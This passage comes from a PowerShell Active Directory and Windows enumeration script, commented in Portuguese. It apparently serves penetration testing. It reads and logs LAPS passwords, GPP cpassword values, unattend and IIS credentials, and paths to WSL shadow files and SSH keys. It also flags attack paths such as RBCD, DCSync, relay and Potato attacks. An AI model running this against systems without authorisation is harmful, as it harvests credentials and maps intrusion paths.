            "  RBCD: $dn -- AllowedToActOnBehalf definido" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "RBCD" -Item $dn -Detail "msDS-AllowedToActOnBehalfOfOtherIdentity configurado -- possivel abuse path" -Severity High
        }
        if ($rbcdResults.Count -eq 0) {
            "[info] Nenhum objeto com RBCD configurado" | Out-File $Out -Append -Encoding utf8
        }
    } catch { "[info] RBCD: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- LAPS v2 (Windows LAPS) ---
Try-Sec "LAPS V2 (WINDOWS LAPS)" {
    "=== LAPS v2 (Windows LAPS) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $lapsV2 = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Policies\LAPS" -ErrorAction SilentlyContinue
        if ($lapsV2) {
            $lapsV2 | Out-File $Out -Append -Encoding utf8
            $backupDir = $lapsV2.BackupDirectory
            $encEnabled = $lapsV2.ADPasswordEncryptionEnabled
            $detail = "BackupDir=$backupDir | Encryption=$encEnabled"
            if ($backupDir -eq 1) {
                Add-Finding -Category "LAPS v2" -Item "Windows LAPS (AD)" -Detail "$detail -- backup para AD" -Severity Info
            } elseif ($backupDir -eq 2) {
                Add-Finding -Category "LAPS v2" -Item "Windows LAPS (Azure AD)" -Detail "$detail -- backup para Azure AD" -Severity Info
            }
            if (-not $encEnabled -or $encEnabled -eq 0) {
                Add-Finding -Category "LAPS v2" -Item "LAPS sem encryption" -Detail "ADPasswordEncryptionEnabled=0 -- senha em cleartext no AD" -Severity High
            }
        }
        # Tentar ler senha LAPS do objeto computer
        $compName = $env:COMPUTERNAME
        $compSearch = [adsisearcher]"(&(objectClass=computer)(cn=$compName))"
        $compSearch.PropertiesToLoad.AddRange(@("ms-mcs-admpwd","ms-mcs-admpwdexpirationtime","msLAPS-Password","msLAPS-PasswordExpirationTime"))
        $comp = $compSearch.FindOne()
        if ($comp) {
            $legacyPwd = $comp.Properties["ms-mcs-admpwd"] | Select-Object -First 1
            $v2Pwd = $comp.Properties["mslaps-password"] | Select-Object -First 1
            if ($legacyPwd) {
                "  [!] LAPS Legacy Password: $legacyPwd" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "LAPS" -Item "LAPS Password Readable" -Detail "ms-Mcs-AdmPwd legivel -- senha do admin local exposta" -Severity Critical
            }
            if ($v2Pwd) {
                "  [!] LAPS v2 Password blob found" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "LAPS v2" -Item "LAPS v2 Password Readable" -Detail "msLAPS-Password legivel" -Severity Critical
            }
        }
    } catch { "[info] LAPS v2: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- gMSA (Group Managed Service Accounts) ---
Try-Sec "GMSA ACCOUNTS" {
    "=== gMSA (Group Managed Service Accounts) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $gmsaSearch = [adsisearcher]"(objectClass=msDS-GroupManagedServiceAccount)"
        $gmsaSearch.PropertiesToLoad.AddRange(@("cn","dnshostname","msds-managedpasswordid","msds-groupmsamembership","serviceprincipalname"))
        $gmsas = $gmsaSearch.FindAll()
        foreach ($g in $gmsas) {
            $cn = ($g.Properties["cn"] | Select-Object -First 1)
            $dns = ($g.Properties["dnshostname"] | Select-Object -First 1)
            $spn = $g.Properties["serviceprincipalname"] -join "; "
            "  gMSA: $cn | DNS=$dns | SPN=$spn" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "gMSA" -Item $cn -Detail "DNS=$dns SPN=$spn -- se temos acesso, podemos ler a senha" -Severity Medium
        }
        if ($gmsas.Count -eq 0) {
            "[info] Nenhum gMSA encontrado" | Out-File $Out -Append -Encoding utf8
        }
    } catch { "[info] gMSA: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- AdminSDHolder abuse ---
Try-Sec "ADMINSDHOLDER" {
    "=== AdminSDHolder ===" | Out-File $Out -Append -Encoding utf8
    try {
        $configNC = ([adsi]"LDAP://RootDSE").configurationNamingContext
        $domainNC = ([adsi]"LDAP://RootDSE").defaultNamingContext
        $sdHolder = [adsi]"LDAP://CN=AdminSDHolder,CN=System,$domainNC"
        if ($sdHolder) {
            $sd = $sdHolder.ObjectSecurity
            foreach ($ace in $sd.Access) {
                $identity = $ace.IdentityReference.Value
                if ($identity -notmatch 'Domain Admins|Enterprise Admins|SYSTEM|Administrators|Account Operators|Schema Admins') {
                    if ($ace.ActiveDirectoryRights -match 'GenericAll|GenericWrite|WriteDacl|WriteOwner|WriteProperty') {
                        "  [!] $identity tem $($ace.ActiveDirectoryRights) no AdminSDHolder" | Out-File $Out -Append -Encoding utf8
                        Add-Finding -Category "AdminSDHolder" -Item $identity -Detail "$($ace.ActiveDirectoryRights) -- pode propagar permissoes para objetos protegidos" -Severity Critical
                    }
                }
            }
        }
    } catch { "[info] AdminSDHolder: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- DNS Admin abuse ---
Try-Sec "DNS ADMIN ABUSE" {
    "=== DNS Admin Group ===" | Out-File $Out -Append -Encoding utf8
    try {
        $dnsAdmins = [adsisearcher]"(&(objectCategory=group)(cn=DnsAdmins))"
        $result = $dnsAdmins.FindOne()
        if ($result) {
            $members = $result.Properties["member"]
            foreach ($m in $members) {
                "  DnsAdmin: $m" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "DNS Admin" -Item $m -Detail "Membro de DnsAdmins -- pode carregar DLL arbitraria no dns.exe (DC privesc)" -Severity High
            }
        }
    } catch { }
    # Verificar se usuario atual e DnsAdmin
    $groupsCheck = whoami /groups 2>$null
    if ($groupsCheck -match 'DnsAdmins') {
        Add-Finding -Category "DNS Admin" -Item "CURRENT USER" -Detail "Usuario atual e DnsAdmin -- pode executar DLL no DC via dnscmd" -Severity Critical
    }
}

# --- Backup Operators abuse ---
Try-Sec "BACKUP OPERATORS ABUSE" {
    "=== Backup Operators ===" | Out-File $Out -Append -Encoding utf8
    $groupsCheck = whoami /groups 2>$null
    if ($groupsCheck -match 'Backup Operators') {
        Add-Finding -Category "Backup Operators" -Item "CURRENT USER" -Detail "SeBackupPrivilege + SeRestorePrivilege -- pode ler qualquer arquivo incluindo SAM/NTDS.dit" -Severity Critical
    }
    $privs = whoami /priv 2>$null
    $dangerousPrivs = @(
        @{Name='SeBackupPrivilege';Desc='Ler qualquer arquivo (bypass ACL)';Sev='Critical'},
        @{Name='SeRestorePrivilege';Desc='Escrever qualquer arquivo (bypass ACL)';Sev='Critical'},
        @{Name='SeTakeOwnershipPrivilege';Desc='Tomar ownership de qualquer objeto';Sev='Critical'},
        @{Name='SeDebugPrivilege';Desc='Debug qualquer processo (dump LSASS, inject)';Sev='Critical'},
        @{Name='SeImpersonatePrivilege';Desc='Impersonar tokens (Potato attacks)';Sev='High'},
        @{Name='SeAssignPrimaryTokenPrivilege';Desc='Atribuir token primario (Potato)';Sev='High'},
        @{Name='SeLoadDriverPrivilege';Desc='Carregar driver (kernel exploit)';Sev='Critical'},
        @{Name='SeTcbPrivilege';Desc='Act as part of OS (God mode)';Sev='Critical'},
        @{Name='SeCreateTokenPrivilege';Desc='Criar token arbitrario';Sev='Critical'},
        @{Name='SeMachineAccountPrivilege';Desc='Adicionar machine account ao dominio (RBCD)';Sev='High'}
    )
    foreach ($dp in $dangerousPrivs) {
        if ($privs -match "$($dp.Name).*Enabled") {
            Add-Finding -Category "Dangerous Privilege" -Item $dp.Name -Detail "$($dp.Desc) -- HABILITADO" -Severity $dp.Sev
        }
    }
}

# --- Cached GPP passwords (Group Policy Preferences em SYSVOL local) ---
Try-Sec "CACHED GPP LOCAL" {
    "=== Cached GPP (local policy cache) ===" | Out-File $Out -Append -Encoding utf8
    $gppCacheDirs = @(
        "$env:ALLUSERSPROFILE\Microsoft\Group Policy\History",
        "$env:SYSTEMROOT\System32\GroupPolicy\DataStore"
    ) | Where-Object { $_ }
    $rx = 'cpassword="([^"]+)"'
    foreach ($gd in $gppCacheDirs) {
        if (Test-Path $gd) {
            $xmls = Get-ChildItem $gd -Recurse -Include *.xml -ErrorAction SilentlyContinue
            foreach ($x in $xmls) {
                $content = Get-Content $x.FullName -Raw -ErrorAction SilentlyContinue
                if ($content -match $rx) {
                    $cp = $Matches[1]
                    "  [!] $($x.FullName) -> cpassword=$cp" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "GPP cpassword (local cache)" -Item $x.FullName -Detail "cpassword encontrado no cache local de GPO" -Severity Critical
                }
            }
        }
    }
}

# --- Unattend / Sysprep files ---
Try-Sec "UNATTEND / SYSPREP FILES" {
    "=== Unattend / Sysprep Credential Files ===" | Out-File $Out -Append -Encoding utf8
    $unattendPaths = @(
        "C:\unattend.xml", "C:\Windows\Panther\unattend.xml", "C:\Windows\Panther\Unattend\Unattend.xml",
        "C:\Windows\system32\sysprep.inf", "C:\Windows\system32\sysprep\sysprep.xml",
        "C:\Windows\Panther\setupinfo", "C:\Windows\Panther\setupinfo.log",
        "C:\Windows\inf\setupapi.dev.log"
    )
    $pwdRx = '(?i)(password|adminpassword|autologon|userpassword).*?>(.*?)<'
    foreach ($up in $unattendPaths) {
        if (Test-Path $up) {
            $content = Get-Content $up -Raw -ErrorAction SilentlyContinue
            if ($content -match $pwdRx) {
                "  [!] $up contem credencial" | Out-File $Out -Append -Encoding utf8
                $allMatches = [regex]::Matches($content, $pwdRx)
                foreach ($m in $allMatches) {
                    Add-Finding -Category "Unattend Credential" -Item $up -Detail "$($m.Groups[1].Value)=$($m.Groups[2].Value)" -Severity Critical
                }
            } else {
                Add-Finding -Category "Unattend File" -Item $up -Detail "Arquivo existe -- verificar manualmente" -Severity Medium
            }
        }
    }
}

# --- IIS Application Pools (identidades) ---
Try-Sec "IIS APPLICATION POOLS" {
    "=== IIS Application Pools ===" | Out-File $Out -Append -Encoding utf8
    try {
        $appPools = Get-CimInstance -Namespace root/MicrosoftIISv2 -ClassName IIsApplicationPoolSetting -ErrorAction SilentlyContinue
        if (-not $appPools) {
            $webConfigPaths = @("C:\Windows\System32\inetsrv\config\applicationHost.config", "C:\inetpub\wwwroot\web.config")
            foreach ($wcp in $webConfigPaths) {
                if (Test-Path $wcp) {
                    $content = Get-Content $wcp -Raw -ErrorAction SilentlyContinue
                    $poolMatches = [regex]::Matches($content, '(?i)password="([^"]+)"')
                    foreach ($pm in $poolMatches) {
                        "  [!] Senha em $wcp" | Out-File $Out -Append -Encoding utf8
                        Add-Finding -Category "IIS Config" -Item $wcp -Detail "Senha encontrada em config IIS" -Severity Critical
                    }
                    $connMatches = [regex]::Matches($content, '(?i)connectionString="([^"]+)"')
                    foreach ($cm in $connMatches) {
                        $cs = $cm.Groups[1].Value
                        if ($cs -match '(?i)password|pwd') {
                            "  [!] Connection string com senha em $wcp" | Out-File $Out -Append -Encoding utf8
                            Add-Finding -Category "IIS Connection String" -Item $wcp -Detail $cs -Severity Critical
                        }
                    }
                }
            }
        }
    } catch { }
}

# --- Docker / Container escape ---
Try-Sec "DOCKER / CONTAINER" {
    "=== Docker / Container Detection ===" | Out-File $Out -Append -Encoding utf8
    $inContainer = $false
    if (Test-Path "C:\.dockerenv" -ErrorAction SilentlyContinue) { $inContainer = $true; Add-Finding -Category "Container" -Item ".dockerenv" -Detail "Dentro de container Docker" -Severity Info }
    if ($env:CONTAINER -or $env:DOCKER_CONTAINER) { $inContainer = $true }
    # Docker socket
    $dockerPipe = Test-Path "\\.\pipe\docker_engine" -ErrorAction SilentlyContinue
    if ($dockerPipe) {
        "  Docker socket acessivel: \\.\pipe\docker_engine" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "Docker" -Item "Docker Socket" -Detail "\\.\pipe\\docker_engine acessivel -- container escape / host compromise" -Severity Critical
    }
    # Docker Desktop
    $dockerExe = Get-Process docker -ErrorAction SilentlyContinue
    if ($dockerExe) {
        "  Docker process running" | Out-File $Out -Append -Encoding utf8
        try {
            $images = docker images --format "{{.Repository}}:{{.Tag}}" 2>$null
            if ($images) { $images | Out-File $Out -Append -Encoding utf8 }
            $containers = docker ps -a --format "{{.Names}} ({{.Image}}) {{.Status}}" 2>$null
            if ($containers) { $containers | Out-File $Out -Append -Encoding utf8 }
        } catch { }
        Add-Finding -Category "Docker" -Item "Docker Running" -Detail "Docker ativo no host" -Severity Medium
    }
}

# --- WSL (Windows Subsystem for Linux) ---
Try-Sec "WSL DETECTION" {
    "=== WSL (Windows Subsystem for Linux) ===" | Out-File $Out -Append -Encoding utf8
    $wslPath = "$env:LOCALAPPDATA\Packages"
    $wslDistros = Get-ChildItem $wslPath -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'Ubuntu|Debian|Kali|SUSE|Alpine|Fedora|CanonicalGroup' }
    if ($wslDistros) {
        foreach ($d in $wslDistros) {
            "  WSL Distro: $($d.Name)" | Out-File $Out -Append -Encoding utf8
            # Procurar arquivos sensiveis no rootfs
            $rootfs = Join-Path $d.FullName "LocalState\rootfs"
            foreach ($sensitiveFile in @("etc/shadow","etc/passwd","root/.bash_history","home/*/.bash_history","root/.ssh/id_rsa","home/*/.ssh/id_rsa")) {
                $resolved = Get-ChildItem (Join-Path $rootfs $sensitiveFile) -ErrorAction SilentlyContinue
                foreach ($rf in $resolved) {
                    "    [!] $($rf.FullName)" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "WSL" -Item $rf.Name -Detail "WSL sensitive file: $($rf.FullName)" -Severity High
                }
            }
        }
        Add-Finding -Category "WSL" -Item "WSL Installed" -Detail "$($wslDistros.Count) distro(s) -- pode conter credenciais Linux" -Severity Medium
    }
}

# --- Proxy settings / WPAD ---
Try-Sec "PROXY / WPAD" {
    "=== Proxy / WPAD ===" | Out-File $Out -Append -Encoding utf8
    $proxy = Get-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings" -ErrorAction SilentlyContinue
    if ($proxy.ProxyEnable -eq 1) {
        "  Proxy: $($proxy.ProxyServer)" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "Proxy" -Item "HTTP Proxy" -Detail "ProxyServer=$($proxy.ProxyServer)" -Severity Info
    }
    if ($proxy.AutoConfigURL) {
        "  WPAD/PAC: $($proxy.AutoConfigURL)" | Out-File $Out -Append -Encoding utf8
        if ($proxy.AutoConfigURL -match '^http://') {
            Add-Finding -Category "Proxy" -Item "WPAD sem TLS" -Detail "PAC via HTTP: $($proxy.AutoConfigURL) -- MITM/credential relay" -Severity High
        }
    }
    # WPAD via DNS
    try {
        $wpadResolve = Resolve-DnsName wpad -ErrorAction SilentlyContinue
        if ($wpadResolve) {
            $wpadIp = ($wpadResolve | Where-Object { $_.QueryType -eq 'A' }).IPAddress
            "  WPAD DNS resolve: $wpadIp" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "WPAD" -Item "WPAD DNS" -Detail "wpad resolve para $wpadIp -- possivel poisoning target" -Severity Medium
        }
    } catch { }
}

# --- LLMNR / NBT-NS / mDNS (poisoning targets) ---
Try-Sec "LLMNR / NBT-NS / MDNS" {
    "=== LLMNR / NBT-NS / mDNS ===" | Out-File $Out -Append -Encoding utf8
    # LLMNR
    $llmnr = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" -ErrorAction SilentlyContinue
    $llmnrDisabled = $llmnr.EnableMulticast -eq 0
    "LLMNR: $(if ($llmnrDisabled) {'DESABILITADO'} else {'HABILITADO (default)'})" | Out-File $Out -Append -Encoding utf8
    if (-not $llmnrDisabled) {
        Add-Finding -Category "LLMNR" -Item "LLMNR Habilitado" -Detail "Vulneravel a LLMNR poisoning (Responder/Inveigh)" -Severity High
    }
    # NBT-NS
    $nbtAdapters = Get-ChildItem "HKLM:\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces" -ErrorAction SilentlyContinue
    $nbtEnabled = $false
    foreach ($adapter in $nbtAdapters) {
        $nbtOpt = (Get-ItemProperty $adapter.PSPath -ErrorAction SilentlyContinue).NetbiosOptions
        if ($nbtOpt -ne 2) { $nbtEnabled = $true }
    }
    "NBT-NS: $(if ($nbtEnabled) {'HABILITADO em algum adapter'} else {'DESABILITADO'})" | Out-File $Out -Append -Encoding utf8
    if ($nbtEnabled) {
        Add-Finding -Category "NBT-NS" -Item "NetBIOS Name Service" -Detail "NBT-NS habilitado -- vulneravel a poisoning" -Severity High
    }
    # mDNS
    $mdns = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters" -ErrorAction SilentlyContinue
    $mdnsDisabled = $mdns.EnableMDNS -eq 0
    "mDNS: $(if ($mdnsDisabled) {'DESABILITADO'} else {'HABILITADO (default)'})" | Out-File $Out -Append -Encoding utf8
    if (-not $mdnsDisabled) {
        Add-Finding -Category "mDNS" -Item "mDNS Habilitado" -Detail "Multicast DNS habilitado -- possivel poisoning" -Severity Medium
    }
}

# --- IPv6 (relay attacks) ---
Try-Sec "IPV6 RELAY SURFACE" {
    "=== IPv6 (mitm6/relay) ===" | Out-File $Out -Append -Encoding utf8
    $ipv6Adapters = Get-NetIPAddress -AddressFamily IPv6 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notmatch '^::1$|^fe80::1$' }
    if ($ipv6Adapters) {
        foreach ($a in $ipv6Adapters) {
            "  $($a.InterfaceAlias): $($a.IPAddress)" | Out-File $Out -Append -Encoding utf8
        }
        $hasDHCPv6 = Get-NetIPInterface -AddressFamily IPv6 -ErrorAction SilentlyContinue | Where-Object { $_.Dhcp -eq 'Enabled' }
        if ($hasDHCPv6) {
            Add-Finding -Category "IPv6" -Item "DHCPv6 Enabled" -Detail "DHCPv6 habilitado -- vulneravel a mitm6 relay" -Severity High
        }
    }
}

# --- NTLM Settings (NTLMv1 / signing) ---
Try-Sec "NTLM SETTINGS" {
    "=== NTLM Configuration ===" | Out-File $Out -Append -Encoding utf8
    $lmCompat = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -ErrorAction SilentlyContinue).LmCompatibilityLevel
    "LmCompatibilityLevel: $lmCompat" | Out-File $Out -Append -Encoding utf8
    if ($null -eq $lmCompat -or $lmCompat -lt 3) {
        Add-Finding -Category "NTLM" -Item "NTLMv1 Allowed" -Detail "LmCompatibilityLevel=$lmCompat (< 3) -- NTLMv1 hashes capturaveis/crackaveis" -Severity High
    }
    # SMB Signing
    $smbSign = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters" -ErrorAction SilentlyContinue
    $requireSign = $smbSign.RequireSecuritySignature
    "SMB Server RequireSecuritySignature: $requireSign" | Out-File $Out -Append -Encoding utf8
    if ($requireSign -ne 1) {
        Add-Finding -Category "SMB" -Item "SMB Signing Not Required" -Detail "RequireSecuritySignature=$requireSign -- vulneravel a NTLM relay" -Severity High
    }
    $smbClient = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters" -ErrorAction SilentlyContinue
    "SMB Client RequireSecuritySignature: $($smbClient.RequireSecuritySignature)" | Out-File $Out -Append -Encoding utf8
    # LDAP Signing
    $ldapSign = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\NTDS\Parameters" -ErrorAction SilentlyContinue).LDAPServerIntegrity
    if ($null -ne $ldapSign) {
        "LDAP Server Signing: $ldapSign" | Out-File $Out -Append -Encoding utf8
        if ($ldapSign -lt 2) {
            Add-Finding -Category "LDAP" -Item "LDAP Signing Not Required" -Detail "LDAPServerIntegrity=$ldapSign -- LDAP relay possivel" -Severity High
        }
    }
}

# --- Coerce / PetitPotam / PrinterBug surface ---
Try-Sec "COERCE ATTACK SURFACE" {
    "=== Coerce Attack Surface (PetitPotam/PrinterBug/DFSCoerce) ===" | Out-File $Out -Append -Encoding utf8
    # EFS (PetitPotam)
    $efsSvc = Get-Service EFS -ErrorAction SilentlyContinue
    if ($efsSvc -and $efsSvc.Status -eq 'Running') {
        "  EFS Service: Running" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "Coerce" -Item "EFS Running (PetitPotam)" -Detail "EFS ativo -- alvo para PetitPotam NTLM coerce" -Severity Medium
    }
    # Spooler (PrinterBug)
    $spoolSvc = Get-Service Spooler -ErrorAction SilentlyContinue
    if ($spoolSvc -and $spoolSvc.Status -eq 'Running') {
        "  Spooler Service: Running" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "Coerce" -Item "Spooler Running (PrinterBug)" -Detail "Spooler ativo -- alvo para SpoolSample/PrinterBug" -Severity Medium
    }
    # WebClient (WebDAV coerce for local relay)
    $webclientSvc = Get-Service WebClient -ErrorAction SilentlyContinue
    if ($webclientSvc -and $webclientSvc.Status -eq 'Running') {
        "  WebClient Service: Running" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "Coerce" -Item "WebClient Running" -Detail "WebDAV client ativo -- permite NTLM coerce local sem SMB signing" -Severity High
    }
}

# --- Machine Account Quota ---
Try-Sec "MACHINE ACCOUNT QUOTA" {
    "=== ms-DS-MachineAccountQuota ===" | Out-File $Out -Append -Encoding utf8
    try {
        $domainNC = ([adsi]"LDAP://RootDSE").defaultNamingContext
        $domain = [adsi]"LDAP://$domainNC"
        $maq = $domain.Properties["ms-DS-MachineAccountQuota"] | Select-Object -First 1
        "MachineAccountQuota: $maq" | Out-File $Out -Append -Encoding utf8
        if ($maq -gt 0) {
            Add-Finding -Category "AD Config" -Item "MachineAccountQuota=$maq" -Detail "Usuarios podem criar ate $maq machine accounts -- util para RBCD abuse" -Severity High
        }
    } catch { "[info] MAQ: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- Password Policy ---
Try-Sec "PASSWORD POLICY" {
    "=== Domain Password Policy ===" | Out-File $Out -Append -Encoding utf8
    try {
        $domainNC = ([adsi]"LDAP://RootDSE").defaultNamingContext
        $domain = [adsi]"LDAP://$domainNC"
        $lockout = $domain.Properties["lockoutThreshold"] | Select-Object -First 1
        $lockoutDuration = $domain.Properties["lockoutDuration"] | Select-Object -First 1
        $minPwdLen = $domain.Properties["minPwdLength"] | Select-Object -First 1
        $pwdHistory = $domain.Properties["pwdHistoryLength"] | Select-Object -First 1
        $pwdComplexity = $domain.Properties["pwdProperties"] | Select-Object -First 1
        "  MinPasswordLength: $minPwdLen" | Out-File $Out -Append -Encoding utf8
        "  LockoutThreshold: $lockout" | Out-File $Out -Append -Encoding utf8
        "  PwdHistoryLength: $pwdHistory" | Out-File $Out -Append -Encoding utf8
        "  PwdProperties: $pwdComplexity" | Out-File $Out -Append -Encoding utf8
        if ($lockout -eq 0) {
            Add-Finding -Category "Password Policy" -Item "No Account Lockout" -Detail "LockoutThreshold=0 -- brute force sem lockout" -Severity High
        }
        if ($minPwdLen -lt 8) {
            Add-Finding -Category "Password Policy" -Item "Weak MinLength" -Detail "MinPwdLength=$minPwdLen (< 8)" -Severity Medium
        }
    } catch { "[info] Password Policy: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
    # Local password policy
    "=== Local Password Policy ===" | Out-File $Out -Append -Encoding utf8
    net accounts 2>$null | Out-File $Out -Append -Encoding utf8
}

# --- Fine-grained password policies ---
Try-Sec "FINE-GRAINED PASSWORD POLICIES" {
    "=== Fine-Grained Password Policies (PSOs) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $configNC = ([adsi]"LDAP://RootDSE").configurationNamingContext
        $domainNC = ([adsi]"LDAP://RootDSE").defaultNamingContext
        $psoSearch = [adsisearcher]"(objectClass=msDS-PasswordSettings)"
        $psoSearch.SearchRoot = [adsi]"LDAP://CN=Password Settings Container,CN=System,$domainNC"
        $psoSearch.PropertiesToLoad.AddRange(@("cn","msds-lockoutthreshold","msds-minimumpasswordlength","msds-psoappliesto","msds-passwordcomplexityenabled"))
        $psos = $psoSearch.FindAll()
        foreach ($pso in $psos) {
            $name = ($pso.Properties["cn"] | Select-Object -First 1)
            $lockout = ($pso.Properties["msds-lockoutthreshold"] | Select-Object -First 1)
            $minLen = ($pso.Properties["msds-minimumpasswordlength"] | Select-Object -First 1)
            $appliesTo = $pso.Properties["msds-psoappliesto"] -join "; "
            "  PSO: $name | Lockout=$lockout | MinLen=$minLen | AppliesTo=$appliesTo" | Out-File $Out -Append -Encoding utf8
            if ($lockout -eq 0) {
                Add-Finding -Category "FGPP" -Item $name -Detail "LockoutThreshold=0 para $appliesTo" -Severity High
            }
        }
    } catch { "[info] FGPP: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- Trust relationships ---
Try-Sec "AD TRUST RELATIONSHIPS" {
    "=== Active Directory Trust Relationships ===" | Out-File $Out -Append -Encoding utf8
    try {
        $trustSearch = [adsisearcher]"(objectClass=trustedDomain)"
        $trustSearch.PropertiesToLoad.AddRange(@("cn","trustdirection","trusttype","trustattributes","flatname"))
        $trusts = $trustSearch.FindAll()
        foreach ($t in $trusts) {
            $name = ($t.Properties["cn"] | Select-Object -First 1)
            $dir = ($t.Properties["trustdirection"] | Select-Object -First 1)
            $type = ($t.Properties["trusttype"] | Select-Object -First 1)
            $attrs = ($t.Properties["trustattributes"] | Select-Object -First 1)
            $dirStr = switch ($dir) { 0 {"Disabled"} 1 {"Inbound"} 2 {"Outbound"} 3 {"Bidirectional"} default {"$dir"} }
            $typeStr = switch ($type) { 1 {"Downlevel (NT)"} 2 {"Uplevel (AD)"} 3 {"MIT (Kerberos)"} 4 {"DCE"} default {"$type"} }
            "  Trust: $name | Dir=$dirStr | Type=$typeStr | Attrs=$attrs" | Out-File $Out -Append -Encoding utf8
            $sidFiltering = -not ($attrs -band 4)
            if (-not $sidFiltering) {
                Add-Finding -Category "AD Trust" -Item $name -Detail "SID Filtering DESABILITADO (TRUST_ATTRIBUTE_QUARANTINED_DOMAIN=0) -- SID history abuse" -Severity Critical
            }
            Add-Finding -Category "AD Trust" -Item $name -Detail "Direction=$dirStr Type=$typeStr -- lateral movement cross-forest" -Severity Medium
        }
    } catch { "[info] Trusts: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- ACL abuse paths (GenericAll/WriteDacl/WriteOwner on key objects) ---
Try-Sec "AD ACL ABUSE PATHS" -SkipOnQuick {
    "=== AD ACL Abuse Paths ===" | Out-File $Out -Append -Encoding utf8
    try {
        $interestingTargets = @()
        foreach ($groupName in @("Domain Admins","Enterprise Admins","Domain Controllers","Cert Publishers","Account Operators")) {
            $search = [adsisearcher]"(&(objectCategory=group)(cn=$groupName))"
            $result = $search.FindOne()
            if ($result) { $interestingTargets += @{Name=$groupName;DN=($result.Properties["distinguishedname"] | Select-Object -First 1);Entry=$result.GetDirectoryEntry()} }
        }
        $domainNC = ([adsi]"LDAP://RootDSE").defaultNamingContext
        $domainObj = [adsi]"LDAP://$domainNC"
        $interestingTargets += @{Name="Domain Root";DN=$domainNC;Entry=$domainObj}
        foreach ($target in $interestingTargets) {
            if (-not $target.Entry) { continue }
            try {
                $sd = $target.Entry.ObjectSecurity
                foreach ($ace in $sd.Access) {
                    $id = $ace.IdentityReference.Value
                    if ($id -match 'Domain Admins|Enterprise Admins|SYSTEM|NT AUTHORITY|BUILTIN\\Administrators|Schema Admins') { continue }
                    $rights = $ace.ActiveDirectoryRights.ToString()
                    if ($rights -match 'GenericAll|GenericWrite|WriteDacl|WriteOwner|WriteProperty|Self') {
                        $propGuid = $ace.ObjectType.ToString()
                        $detail = "$id -> $($target.Name) : $rights"
                        if ($propGuid -ne '00000000-0000-0000-0000-000000000000') { $detail += " (Property: $propGuid)" }
                        "  [!] $detail" | Out-File $Out -Append -Encoding utf8
                        $sev = if ($rights -match 'GenericAll|WriteDacl|WriteOwner') { 'Critical' } else { 'High' }
                        Add-Finding -Category "AD ACL Abuse" -Item "$id -> $($target.Name)" -Detail "$rights -- abuse path para $($target.Name)" -Severity $sev
                    }
                }
            } catch { }
        }
    } catch { "[info] ACL Abuse: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- DCSync rights check ---
Try-Sec "DCSYNC RIGHTS" {
    "=== DCSync Rights (Replicating Directory Changes) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $domainNC = ([adsi]"LDAP://RootDSE").defaultNamingContext
        $domainObj = [adsi]"LDAP://$domainNC"
        $sd = $domainObj.ObjectSecurity
        $dsReplicationGetChanges = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"
        $dsReplicationGetChangesAll = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
        $dcsyncUsers = @{}
        foreach ($ace in $sd.Access) {
            $id = $ace.IdentityReference.Value
            if ($id -match 'Domain Controllers|Enterprise Domain Controllers|SYSTEM') { continue }
            $objType = $ace.ObjectType.ToString()
            if ($objType -eq $dsReplicationGetChanges -or $objType -eq $dsReplicationGetChangesAll) {
                if (-not $dcsyncUsers.ContainsKey($id)) { $dcsyncUsers[$id] = @() }
                $dcsyncUsers[$id] += $objType
            }
        }
        foreach ($user in $dcsyncUsers.Keys) {
            $rights = $dcsyncUsers[$user]
            $hasBoth = ($rights -contains $dsReplicationGetChanges) -and ($rights -contains $dsReplicationGetChangesAll)
            if ($hasBoth) {
                "  [!] $user tem DCSync rights (GetChanges + GetChangesAll)" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "DCSync" -Item $user -Detail "Replicating Directory Changes + All -- pode extrair todos os hashes do dominio" -Severity Critical
            } else {
                "  $user tem replication parcial: $($rights -join ', ')" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "DCSync Partial" -Item $user -Detail "Replication parcial: $($rights -join ', ')" -Severity High
            }
        }
    } catch { "[info] DCSync: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# --- SID History ---
Try-Sec "SID HISTORY" {
